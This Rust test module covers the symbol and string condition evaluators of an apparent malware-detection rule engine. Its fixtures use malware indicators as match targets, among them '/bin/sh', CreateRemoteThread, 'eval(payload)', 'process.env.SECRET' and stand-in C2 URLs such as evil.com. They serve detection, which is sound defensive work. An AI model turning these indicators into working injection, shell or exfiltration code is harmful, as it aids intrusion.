//! Test module.
#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]

//! Tests for symbol and string-based condition evaluators.

use super::*;
use crate::composite_rules::condition::{NotException, StringValidator, SymbolKind};
use crate::composite_rules::context::{ConditionResult, EvaluationContext, StringParams};
use crate::composite_rules::types::{FileType, Platform};
use crate::types::{AnalysisReport, Export, Function, Import, StringInfo, StringType, TargetInfo};

fn eval_symbol<'a>(
    exact: Option<&String>,
    substr: Option<&String>,
    pattern: Option<&String>,
    platforms: Option<&Vec<Platform>>,
    _compiled_regex: Option<&regex::Regex>,
    not: Option<&Vec<NotException>>,
    ctx: &EvaluationContext<'a>,
) -> ConditionResult {
    eval_symbol_with_kind(
        exact,
        substr,
        pattern,
        platforms,
        None,
        _compiled_regex,
        not,
        ctx,
    )
}

fn eval_symbol_with_kind<'a>(
    exact: Option<&String>,
    substr: Option<&String>,
    pattern: Option<&String>,
    platforms: Option<&Vec<Platform>>,
    kind: Option<SymbolKind>,
    _compiled_regex: Option<&regex::Regex>,
    not: Option<&Vec<NotException>>,
    ctx: &EvaluationContext<'a>,
) -> ConditionResult {
    super::eval_symbol(
        exact, substr, pattern, platforms, None, kind, not, None, ctx,
    )
}

/// `super::eval_raw` with no length bounds, and `external_ip` standing in
/// for the validator.
fn eval_raw<'a>(
    pattern: TextPattern<'_>,
    external_ip: bool,
    not: Option<&Vec<NotException>>,
    location: &ContentLocationParams,
    ctx: &EvaluationContext<'a>,
    trait_id: Option<&str>,
) -> ConditionResult {
    super::eval_raw(
        pattern,
        (None, None),
        external_ip.then_some(crate::composite_rules::condition::StringValidator::ExternalIp),
        not,
        location,
        ctx,
        trait_id,
    )
}

/// `super::eval_encoded` with `external_ip` standing in for the validator.
fn eval_encoded<'a>(
    encoding: Option<&crate::composite_rules::condition::EncodingSpec>,
    pattern: TextPattern<'_>,
    location: &ContentLocationParams,
    external_ip: bool,
    not: Option<&Vec<crate::composite_rules::condition::NotException>>,
    ctx: &EvaluationContext<'a>,
) -> ConditionResult {
    super::eval_encoded(
        encoding,
        pattern,
        location,
        external_ip.then_some(crate::composite_rules::condition::StringValidator::ExternalIp),
        not,
        ctx,
    )
}

fn create_test_report() -> AnalysisReport {
    let target = TargetInfo {
        path: "/test/binary".to_string(),
        file_type: "elf".to_string(),
        size_bytes: 1024,
        sha256: "abc123".to_string(),
        architectures: Some(vec!["x86_64".to_string()]),
    };
    AnalysisReport::new(target)
}

fn create_test_context<'a>(report: &'a AnalysisReport, data: &'a [u8]) -> EvaluationContext<'a> {
    EvaluationContext::test_only_new(report, data, FileType::All)
}

#[test]
fn offsetless_export_uses_only_unique_delimited_dynamic_string() {
    let mut report = create_test_report();
    report
        .exports
        .push(Export::new("_kDartIsolateSnapshotData", None));
    let bytes = b"prefix\0_kDartIsolateSnapshotData\0suffix";
    report.sections.push(crate::types::Section {
        name: ".dynstr".into(),
        address: None,
        offset: Some(6),
        size: 27,
        entropy: 0.0,
        permissions: None,
        flags: Vec::new(),
    });
    let ctx = create_test_context(&report, bytes);
    let name = "kDartIsolateSnapshotData".to_string();
    let result = eval_symbol(Some(&name), None, None, None, None, None, &ctx);
    assert_eq!(result.evidence[0].location.as_deref(), Some("0x8"));
    assert_eq!(
        super::symbol_string::elf_export_name_offset(&ctx, "other"),
        None
    );

    let mut duplicate = report.clone();
    duplicate.sections[0].size = 53;
    let bytes = b"prefix\0_kDartIsolateSnapshotData\0_kDartIsolateSnapshotData\0";
    let ctx = create_test_context(&duplicate, bytes);
    assert_eq!(
        super::symbol_string::elf_export_name_offset(&ctx, &name),
        None
    );
}

#[test]
fn encoded_regex_requires_overlap_with_a_unicode_escape() {
    let pattern = r#"require\("vm"\)"#.to_string();
    for (source, decoded, expected) in [
        (
            r#"const value = "\u0061"; require("vm")"#,
            r#"const value = "a"; require("vm")"#,
            false,
        ),
        (
            r#"const value = "\u0061"; require("vm"); require("\u0076m")"#,
            r#"const value = "a"; require("vm"); require("vm")"#,
            true,
        ),
        ("unreplayable", r#"require("vm")"#, true),
    ] {
        let mut report = create_test_report();
        report.strings.push(StringInfo {
            value: decoded.to_string().into(),
            offset: Some(0),
            encoding: "utf-8".into(),
            string_type: None,
            section: None,
            encoding_chain: vec!["unicode-escape".into()],
            fragments: None,
        });
        let ctx = create_test_context(&report, source.as_bytes());
        let result = eval_encoded(
            None,
            TextPattern {
                regex: Some(&pattern),
                ..TextPattern::default()
            },
            &ContentLocationParams::default(),
            false,
            None,
            &ctx,
        );
        assert_eq!(result.matched, expected, "{source}");
    }
}

#[test]
fn raw_regex_retains_later_offsets_for_proximity() {
    let report = create_test_report();
    let data = b"task.run(); unrelated code; task.run();";
    let ctx = create_test_context(&report, data);
    let pattern = r"task\.run\(\)".to_string();
    let result = eval_raw(
        TextPattern {
            regex: Some(&pattern),
            ..TextPattern::default()
        },
        false,
        None,
        &ContentLocationParams::default(),
        &ctx,
        None,
    );
    assert!(result.matched);
    assert_eq!(result.match_count, 2);
    let offsets: Vec<u64> = result
        .evidence
        .iter()
        .flat_map(|evidence| evidence.offsets.iter().copied())
        .collect();
    assert_eq!(
        offsets,
        vec![0, 28],
        "proximity needs later occurrences too"
    );
}

#[test]
fn raw_regex_proximity_guard_preserves_fast_path_and_nesting() {
    let report = create_test_report();
    let data = b"task.run(); unrelated code; task.run();";
    let ctx = create_test_context(&report, data);
    let pattern = r"task\.run\(\)".to_string();
    let _count = MatchCountGuard::set(false);
    let run = || {
        eval_raw(
            TextPattern {
                regex: Some(&pattern),
                ..TextPattern::default()
            },
            false,
            None,
            &ContentLocationParams::default(),
            &ctx,
            None,
        )
    };
    assert_eq!(run().match_count, 1, "ordinary presence checks stay cheap");
    {
        let _locations = MatchLocationsGuard::set(true);
        let _nested = MatchLocationsGuard::set(false);
        let _nested_count = MatchCountGuard::set(false);
        let result = run();
        assert_eq!(result.match_count, 2);
        assert_eq!(result.evidence[0].offsets, vec![0, 28]);
    }
    assert_eq!(run().match_count, 1, "guard restores the previous state");
}

#[test]
fn raw_regex_locations_keep_each_matching_value_and_length() {
    for (data, pattern) in [
        (
            "task.run(); task.execute(); task.run();",
            r"task\.[a-z]+\(\)",
        ),
        (
            "tâche.run(); tâche.execute(); tâche.run();",
            r"tâche\.[a-z]+\(\)",
        ),
    ] {
        let report = create_test_report();
        let ctx = create_test_context(&report, data.as_bytes());
        let _count = MatchCountGuard::set(false);
        let _locations = MatchLocationsGuard::set(true);
        let result = eval_raw(
            TextPattern {
                regex: Some(&pattern.to_string()),
                ..TextPattern::default()
            },
            false,
            None,
            &ContentLocationParams::default(),
            &ctx,
            None,
        );
        assert!(result.matched);
        assert_eq!(result.match_count, 3);
        assert_eq!(
            result.evidence.len(),
            2,
            "only identical matches share offsets"
        );
        assert_eq!(result.evidence[0].offsets.len(), 2);
        assert_eq!(result.evidence[1].offsets.len(), 1);
        for item in &result.evidence {
            assert_eq!(item.count, item.offsets.len());
            for offset in &item.offsets {
                let offset = usize::try_from(*offset).unwrap();
                let length =
                    usize::try_from(item.match_len.unwrap_or(item.value.len() as u64)).unwrap();
                assert_eq!(
                    &data.as_bytes()[offset..offset + length],
                    item.value.as_bytes()
                );
            }
        }
    }
}

#[test]
fn test_eval_symbol_fact_member_location_required_without_offset() {
    let mut report = create_test_report();
    report.filefacts = Some(crate::types::FilefactsView {
        symbols: vec![filefacts::Symbol::Member {
            path: "process.env".to_string(),
            offset: Some(4),
        }],
        ..Default::default()
    });
    let ctx = create_test_context(&report, b"process.env.SECRET");
    let exact = "process.env".to_string();

    let result = super::eval_symbol_fact(SymbolKind::Member, Some(&exact), None, None, None, &ctx);

    assert!(result.matched);
    assert_eq!(result.evidence[0].location.as_deref(), Some("0x4"));
}

#[test]
fn test_eval_call_location_required_without_offset() {
    let mut report = create_test_report();
    report.filefacts = Some(crate::types::FilefactsView {
        symbols: vec![filefacts::Symbol::Call {
            target: Some("eval".to_string()),
            args: Vec::new(),
            offset: Some(0),
        }],
        ..Default::default()
    });
    let ctx = create_test_context(&report, b"eval(payload)");
    let exact = "eval".to_string();

    let result = super::eval_call(
        Some(&exact),
        None,
        None,
        None,
        None,
        super::CallSite::default(),
        &ctx,
    );

    assert!(result.matched);
    assert_eq!(result.evidence[0].location.as_deref(), Some("0x0"));
}

// =============================================================================
// eval_symbol tests
// =============================================================================

#[test]
fn test_eval_symbol_exact_match() {
    let mut report = create_test_report();
    report.imports.push(Import {
        symbol: "socket".to_string(),
        library: None,
        offset: None,
        alias: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let result = eval_symbol(
        Some(&"socket".to_string()),
        None,
        None,
        None,
        None,
        None,
        &ctx,
    );

    assert!(result.matched);
    assert_eq!(result.evidence.len(), 1);
    assert_eq!(result.evidence[0].value, "socket");
}

#[test]
fn test_eval_symbol_exact_match_with_leading_underscore() {
    let mut report = create_test_report();
    // Import::new normalizes "_socket" → "socket" at load time
    report.imports.push(Import::new("_socket", None));
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    // Pattern with leading underscore should be normalized to match
    let result = eval_symbol(
        Some(&"_socket".to_string()),
        None,
        None,
        None,
        None,
        None,
        &ctx,
    );
    assert!(
        result.matched,
        "Pattern '_socket' should be normalized to 'socket' and match"
    );

    // Pattern without underscore should also match
    let result2 = eval_symbol(
        Some(&"socket".to_string()),
        None,
        None,
        None,
        None,
        None,
        &ctx,
    );
    assert!(result2.matched, "Pattern 'socket' should match directly");
}

#[test]
fn test_eval_symbol_substr_normalized() {
    let mut report = create_test_report();
    // "__libc_start_main" → "libc_start_main" after normalization
    report.imports.push(Import::new("__libc_start_main", None));
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    // Substr with leading underscores should be normalized
    let result = eval_symbol(
        None,
        Some(&"__libc_start".to_string()),
        None,
        None,
        None,
        None,
        &ctx,
    );
    assert!(
        result.matched,
        "Substr '__libc_start' should normalize to 'libc_start' and match 'libc_start_main'"
    );
}

#[test]
fn test_eval_symbol_substr_match() {
    let mut report = create_test_report();
    report.imports.push(Import {
        symbol: "CreateRemoteThread".to_string(),
        library: Some("kernel32.dll".to_string()),
        offset: None,
        alias: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let result = eval_symbol(
        None,
        Some(&"RemoteThread".to_string()),
        None,
        None,
        None,
        None,
        &ctx,
    );

    assert!(result.matched);
    assert_eq!(result.evidence[0].value, "CreateRemoteThread");
}

#[test]
fn test_eval_symbol_regex_match() {
    let mut report = create_test_report();
    report.imports.push(Import {
        symbol: "connect".to_string(),
        library: None,
        offset: None,
        alias: None,
    });
    report.imports.push(Import {
        symbol: "accept".to_string(),
        library: None,
        offset: None,
        alias: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let pattern = "connect|accept".to_string();
    let re = regex::Regex::new(&pattern).unwrap();
    let result = eval_symbol(None, None, Some(&pattern), None, Some(&re), None, &ctx);

    assert!(result.matched);
    assert_eq!(result.evidence.len(), 2);
}

#[test]
fn test_eval_symbol_no_match() {
    let mut report = create_test_report();
    report.imports.push(Import {
        symbol: "malloc".to_string(),
        library: None,
        offset: None,
        alias: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let result = eval_symbol(
        Some(&"socket".to_string()),
        None,
        None,
        None,
        None,
        None,
        &ctx,
    );

    assert!(!result.matched);
    assert!(result.evidence.is_empty());
}

#[test]
fn test_eval_symbol_not_filters_substr_match() {
    // Two imports both match `\w*eval\w*` — `eval` (a real call) and
    // `safe_eval_template` (a helper we want to exclude). A `not:` exception
    // on `template` judges the matched name: it drops the helper, keeps `eval`.
    let mut report = create_test_report();
    report.imports.push(Import {
        symbol: "eval".to_string(),
        library: None,
        offset: None,
        alias: None,
    });
    report.imports.push(Import {
        symbol: "safe_eval_template".to_string(),
        library: None,
        offset: None,
        alias: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let pattern = r"\w*eval\w*".to_string();
    let not = vec![NotException::Shorthand("template".to_string())];

    let result = eval_symbol(None, None, Some(&pattern), None, None, Some(&not), &ctx);

    assert!(result.matched);
    assert_eq!(result.evidence.len(), 1);
    assert_eq!(result.evidence[0].value, "eval");
}

#[test]
fn test_eval_symbol_substr_not_judges_only_the_match() {
    // A `substr: eval` matches only `eval` in `safe_eval_template`, so a
    // `not: template` beside it cannot apply; a `not:` on the match does.
    let mut report = create_test_report();
    report.imports.push(Import {
        symbol: "safe_eval_template".to_string(),
        library: None,
        offset: None,
        alias: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);
    let substr = "eval".to_string();
    let beside = vec![NotException::Shorthand("template".to_string())];
    let on = vec![NotException::Shorthand("eval".to_string())];
    assert!(eval_symbol(None, Some(&substr), None, None, None, Some(&beside), &ctx).matched);
    assert!(!eval_symbol(None, Some(&substr), None, None, None, Some(&on), &ctx).matched);
}

#[test]
fn test_eval_symbol_not_filters_all_matches() {
    // When every match is excluded by `not:`, the condition must report no
    // match — not silently report a hit with empty evidence.
    let mut report = create_test_report();
    report.imports.push(Import {
        symbol: "eval_template".to_string(),
        library: None,
        offset: None,
        alias: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let pattern = r"\w*eval\w*".to_string();
    let not = vec![NotException::Shorthand("template".to_string())];

    let result = eval_symbol(None, None, Some(&pattern), None, None, Some(&not), &ctx);

    assert!(!result.matched);
    assert!(result.evidence.is_empty());
}

#[test]
fn test_eval_symbol_platform_filtering() {
    let mut report = create_test_report();
    report.imports.push(Import {
        symbol: "socket".to_string(),
        library: None,
        offset: None,
        alias: None,
    });
    let data = vec![];
    let mut ctx = create_test_context(&report, &data);
    ctx.platforms = &[Platform::Linux];

    // Should not match - wrong platform
    let result = eval_symbol(
        Some(&"socket".to_string()),
        None,
        None,
        Some(&vec![Platform::Windows]),
        None,
        None,
        &ctx,
    );

    assert!(!result.matched);

    // Should match - correct platform
    let result = eval_symbol(
        Some(&"socket".to_string()),
        None,
        None,
        Some(&vec![Platform::Linux]),
        None,
        None,
        &ctx,
    );

    assert!(result.matched);
}

#[test]
fn test_eval_symbol_platform_all() {
    let mut report = create_test_report();
    report.imports.push(Import {
        symbol: "socket".to_string(),
        library: None,
        offset: None,
        alias: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    // Platform::All should match any platform
    let result = eval_symbol(
        Some(&"socket".to_string()),
        None,
        None,
        Some(&vec![Platform::All]),
        None,
        None,
        &ctx,
    );

    assert!(result.matched);
}

#[test]
fn test_eval_symbol_in_exports() {
    let mut report = create_test_report();
    report.exports.push(Export {
        symbol: "my_exported_function".to_string(),
        offset: Some("0x1000".to_string()),
        forward_to: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let result = eval_symbol(
        None,
        Some(&"exported".to_string()),
        None,
        None,
        None,
        None,
        &ctx,
    );

    assert!(result.matched);
    assert_eq!(result.evidence[0].value, "my_exported_function");
}

#[test]
fn test_eval_symbol_in_functions() {
    let mut report = create_test_report();
    report.functions.push(Function {
        name: "runtime.newproc".to_string(),
        offset: Some("0x2000".to_string()),
        size: Some(100),
        complexity: None,
        calls: vec![],
        control_flow: None,
        register_usage: None,
        constants: vec![],
        signature: None,
        nesting: None,
        call_patterns: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let result = eval_symbol(
        None,
        Some(&"newproc".to_string()),
        None,
        None,
        None,
        None,
        &ctx,
    );

    assert!(result.matched);
    assert_eq!(result.evidence[0].value, "runtime.newproc");
}

#[test]
fn test_eval_symbol_functions_apply_is_check() {
    let mut report = create_test_report();
    for name in [
        "resourceDockerContainerCreate",
        "kqjxwvbnmzqt",
        "zxqvkwpjfbtn",
    ] {
        report.functions.push(Function {
            name: name.to_string(),
            offset: Some("0x2000".to_string()),
            size: Some(100),
            complexity: None,
            calls: vec![],
            control_flow: None,
            register_usage: None,
            constants: vec![],
            signature: None,
            nesting: None,
            call_patterns: None,
        });
    }
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let result = super::eval_symbol(
        None,
        None,
        Some(&r"^\w{6,}$".to_string()),
        None,
        Some(crate::composite_rules::condition::StringValidator::RandomLike),
        Some(SymbolKind::Function),
        None,
        None,
        &ctx,
    );

    assert!(result.matched);
    assert_eq!(result.match_count, 2, "only the generated names count");
    assert!(
        result
            .evidence
            .iter()
            .all(|e| e.value != "resourceDockerContainerCreate")
    );
}

// =============================================================================
// eval_text tests (formerly eval_string)
// =============================================================================

#[test]
fn test_eval_string_exact_match() {
    let mut report = create_test_report();
    report.strings.push(StringInfo {
        value: ("/bin/sh".to_string()).into(),
        offset: Some(0x1000),
        encoding: "utf8".to_string(),
        string_type: Some(StringType::Path),
        section: None,
        encoding_chain: Vec::new(),
        fragments: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let params = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: Some(&"/bin/sh".to_string()),
        substr: None,
        regex: None,
        word: None,
        case_insensitive: false,
        is_check: None,
        section: None,
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };

    let result = eval_text(&params, None, &ctx, None);

    assert!(result.matched);
    assert_eq!(result.evidence[0].value, "/bin/sh");
}

/// Duplicate exact values at distinct offsets both stay in the index.
#[test]
fn test_eval_string_exact_duplicate_offsets() {
    let mut report = create_test_report();
    for off in [0x1000_u64, 0x2000] {
        report.strings.push(StringInfo {
            value: ("/bin/sh".to_string()).into(),
            offset: Some(off),
            encoding: "utf8".to_string(),
            string_type: Some(StringType::Path),
            section: None,
            encoding_chain: Vec::new(),
            fragments: None,
        });
    }
    let data = vec![];
    let ctx = create_test_context(&report, &data);
    let needle = "/bin/sh".to_string();
    let params = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: Some(&needle),
        substr: None,
        regex: None,
        word: None,
        case_insensitive: false,
        is_check: None,
        section: None,
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };
    let result = eval_text(&params, None, &ctx, None);
    assert!(result.matched);
    assert_eq!(result.match_count, 2);
    let idx = ctx
        .string_exact_index()
        .get("/bin/sh")
        .expect("duplicate values share one exact-index key");
    assert_eq!(idx.as_slice(), &[0, 1]);
}

#[test]
fn test_eval_text_regex_length_bounds() {
    let mut report = create_test_report();
    report.strings.push(StringInfo {
        value: ("x".repeat(64)).into(),
        offset: Some(0x1000),
        encoding: "utf8".to_string(),
        string_type: Some(StringType::Path),
        section: None,
        encoding_chain: Vec::new(),
        fragments: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let regex = "[a-z]+".to_string();
    let mut params = StringParams {
        encoding: None,
        length_min: Some(50),
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: None,
        substr: None,
        regex: Some(&regex),
        word: None,
        case_insensitive: false,
        is_check: None,
        section: None,
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };
    // The 64-byte run satisfies length_min: 50 — the loop+bound idiom that
    // replaces counted repetitions like `[a-z]{50,}`.
    assert!(eval_text(&params, None, &ctx, None).matched);

    params.length_min = Some(100);
    assert!(!eval_text(&params, None, &ctx, None).matched);

    params.length_min = None;
    params.length_max = Some(10);
    assert!(!eval_text(&params, None, &ctx, None).matched);
}

#[test]
fn test_eval_text_length_bounds_scan_past_short_match() {
    // A short first match must not shadow a qualifying later run in the
    // same string: the matcher scans on until a span satisfies the bounds.
    let mut report = create_test_report();
    report.strings.push(StringInfo {
        value: (format!("ab {}", "z".repeat(60))).into(),
        offset: Some(0x1000),
        encoding: "utf8".to_string(),
        string_type: Some(StringType::Path),
        section: None,
        encoding_chain: Vec::new(),
        fragments: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let regex = "[a-z]+".to_string();
    let params = StringParams {
        encoding: None,
        length_min: Some(50),
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: None,
        substr: None,
        regex: Some(&regex),
        word: None,
        case_insensitive: false,
        is_check: None,
        section: None,
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };
    let result = eval_text(&params, None, &ctx, None);
    assert!(
        result.matched,
        "the 60-byte run after the 2-byte word must match"
    );
    assert_eq!(result.evidence[0].value, "z".repeat(60));
}

#[test]
fn test_eval_raw_regex_length_bounds() {
    let report = create_test_report();
    let data = format!("header {} tail", "A".repeat(40)).into_bytes();
    let ctx = create_test_context(&report, &data);
    let location = ContentLocationParams::default();
    let regex = "A+".to_string();

    let result = super::eval_raw(
        TextPattern {
            regex: Some(&regex),
            ..TextPattern::default()
        },
        (Some(30), None),
        None,
        None,
        &location,
        &ctx,
        None,
    );
    assert!(result.matched, "40-byte run passes length_min: 30");

    let result = super::eval_raw(
        TextPattern {
            regex: Some(&regex),
            ..TextPattern::default()
        },
        (Some(50), None),
        None,
        None,
        &location,
        &ctx,
        None,
    );
    assert!(!result.matched, "40-byte run fails length_min: 50");
}

#[test]
fn test_eval_string_substr_match() {
    let mut report = create_test_report();
    report.strings.push(StringInfo {
        value: ("http://evil.com/malware".to_string()).into(),
        offset: Some(0x1000),
        encoding: "utf8".to_string(),
        string_type: Some(StringType::Url),
        section: None,
        encoding_chain: Vec::new(),
        fragments: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let params = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: None,
        substr: Some(&"evil.com".to_string()),
        regex: None,
        word: None,
        case_insensitive: false,
        is_check: None,
        section: None,
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };

    let result = eval_text(&params, None, &ctx, None);

    assert!(result.matched);
}

// A `type: text` match against a string that carries no byte offset (e.g. a
// version-resource / derived entry) must still anchor its evidence at a
// resolvable location — its section start, else `0x0` — rather than emitting a
// `None` location. A locationless content match reaches
// `context::report_unanchored`, which logs it as a matcher bug ("content match has
// no file offset"). Regression for that error flood on PE files. The substr form
// takes `eval_text`'s general matching loop (not the exact fast path).
#[test]
fn test_eval_text_offsetless_string_still_anchors() {
    let mut report = create_test_report();
    report.strings.push(StringInfo {
        value: ("EnumSystemLocalesW".to_string()).into(),
        offset: None,
        encoding: "utf8".to_string(),
        string_type: None,
        section: None,
        encoding_chain: Vec::new(),
        fragments: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let params = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: None,
        substr: Some(&"EnumSystemLocales".to_string()),
        regex: None,
        word: None,
        case_insensitive: false,
        is_check: None,
        section: None,
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };

    let result = eval_text(&params, None, &ctx, None);

    assert!(result.matched);
    // Before the fix this was `None`, stranding the match in `report_unanchored`.
    assert!(
        result.evidence[0].location.is_some(),
        "offset-less text match must still carry a location"
    );
    assert_eq!(
        result.evidence[0].byte_offset(),
        Some(0),
        "no offset and no section resolves to the 0x0 fallback anchor"
    );
}

#[test]
fn test_eval_string_regex_match() {
    let mut report = create_test_report();
    report.strings.push(StringInfo {
        value: ("192.168.1.100".to_string()).into(),
        offset: Some(0x1000),
        encoding: "utf8".to_string(),
        string_type: Some(StringType::Ip),
        section: None,
        encoding_chain: Vec::new(),
        fragments: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let pattern = r"\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}".to_string();
    let params = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: None,
        substr: None,
        regex: Some(&pattern),
        word: None,
        case_insensitive: false,
        is_check: None,
        section: None,
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };

    let result = eval_text(&params, None, &ctx, None);

    assert!(result.matched);
}

#[test]
fn test_eval_string_case_insensitive() {
    let mut report = create_test_report();
    report.strings.push(StringInfo {
        value: ("CreateRemoteThread".to_string()).into(),
        offset: Some(0x1000),
        encoding: "utf8".to_string(),
        string_type: None,
        section: None,
        encoding_chain: Vec::new(),
        fragments: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let params = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: Some(&"createremotethread".to_string()),
        substr: None,
        regex: None,
        word: None,
        case_insensitive: true,
        is_check: None,
        section: None,
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };

    let result = eval_text(&params, None, &ctx, None);

    assert!(result.matched);
}

#[test]
fn test_eval_string_not_exception() {
    let mut report = create_test_report();
    report.strings.push(StringInfo {
        value: ("/bin/sh".to_string()).into(),
        offset: Some(0x1000),
        encoding: "utf8".to_string(),
        string_type: Some(StringType::Path),
        section: None,
        encoding_chain: Vec::new(),
        fragments: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let not_exceptions = vec![NotException::Shorthand("/bin/sh".to_string())];
    let params = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: Some(&"/bin/sh".to_string()),
        substr: None,
        regex: None,
        word: None,
        case_insensitive: false,
        is_check: None,
        section: None,
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };

    let result = eval_text(&params, Some(&not_exceptions), &ctx, None);

    // Should not match due to not exception
    assert!(!result.matched);
}

#[test]
fn test_eval_text_uses_raw_search_for_source_files() {
    let report = create_test_report();
    let data = b"#!/bin/sh\n# password marker in comment\n".to_vec();
    let ctx = EvaluationContext::test_only_new(&report, &data, FileType::Shell);
    let pattern = "password marker".to_string();
    let params = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: None,
        substr: Some(&pattern),
        regex: None,
        word: None,
        case_insensitive: false,
        is_check: None,
        section: None,
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };

    let result = eval_text(&params, None, &ctx, None);

    assert!(result.matched);
    assert_eq!(result.evidence[0].method, "raw");
}

#[test]
fn test_eval_string_literal_matches_only_ast_strings() {
    let mut report = create_test_report();
    report.strings.push(StringInfo {
        value: ("not_a_literal".to_string()).into(),
        offset: Some(0x100),
        encoding: "utf8".to_string(),
        string_type: None,
        section: None,
        encoding_chain: Vec::new(),
        fragments: None,
    });
    report.strings.push(StringInfo {
        value: ("literal_value".to_string()).into(),
        offset: Some(0x200),
        encoding: "utf8".to_string(),
        string_type: None,
        section: Some("ast".to_string()),
        encoding_chain: Vec::new(),
        fragments: None,
    });
    let data = vec![];
    let ctx = EvaluationContext::test_only_new(&report, &data, FileType::Python);
    let pattern = "literal_value".to_string();
    let params = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: Some(&pattern),
        substr: None,
        regex: None,
        word: None,
        case_insensitive: false,
        is_check: None,
        section: None,
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };

    let result = eval_string_literal(&params, None, &ctx);

    assert!(result.matched);
    assert_eq!(result.match_count, 1);
    assert_eq!(result.evidence[0].value, "literal_value");
    assert_eq!(result.evidence[0].source, "ast");
}

#[test]
fn literal_query_can_exclude_python_docstrings_without_hiding_runtime_constants() {
    let mut report = create_test_report();
    for (value, offset, section) in [
        ("https://native.example.org/ignored", 1, ".rodata"),
        ("https://docs.example.org/calendar", 10, "ast-docstring"),
        ("https://c2.example.net/payload", 80, "ast"),
    ] {
        report.strings.push(StringInfo {
            value: value.to_string().into(),
            offset: Some(offset),
            encoding: "utf8".into(),
            string_type: None,
            section: Some(section.into()),
            encoding_chain: Vec::new(),
            fragments: None,
        });
    }
    let pattern = "https://".to_string();
    let params = StringParams {
        encoding: None,
        exact: None,
        substr: None,
        regex: Some(&pattern),
        word: None,
        case_insensitive: false,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        is_check: None,
        section: None,
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };
    let ctx = EvaluationContext::test_only_new(&report, &[], FileType::Python);

    assert_eq!(ctx.literal_strings(), &[1, 2]);
    let all_literals = eval_string_literal_with_options(&params, None, &ctx, false);
    assert!(all_literals.matched);
    assert_eq!(all_literals.match_count, 2);

    let runtime_only = eval_string_literal_with_options(&params, None, &ctx, true);
    assert!(runtime_only.matched);
    assert_eq!(runtime_only.match_count, 1);
    assert_eq!(runtime_only.evidence[0].value, "https://");
    assert_eq!(runtime_only.evidence[0].location.as_deref(), Some("0x50"));

    let doc_url = "https://docs.example.org/calendar".to_string();
    let docs_only = StringParams {
        exact: Some(&doc_url),
        regex: None,
        ..params
    };
    assert!(eval_string_literal_with_options(&docs_only, None, &ctx, false).matched);
    assert!(!eval_string_literal_with_options(&docs_only, None, &ctx, true).matched);

    let _boolean = MatchCountGuard::set(false);
    let first = eval_string_literal_with_options(&params, None, &ctx, false);
    assert_eq!(first.match_count, 1);
    assert_eq!(first.evidence.len(), 1);
    // A proximity consumer must still see every location under a boolean
    // count guard, including a later runtime literal after the docstring.
    let _locations = MatchLocationsGuard::set(true);
    let located = eval_string_literal_with_options(&params, None, &ctx, false);
    assert_eq!(located.match_count, 2);
    assert_eq!(located.evidence.len(), 2);
}

#[test]
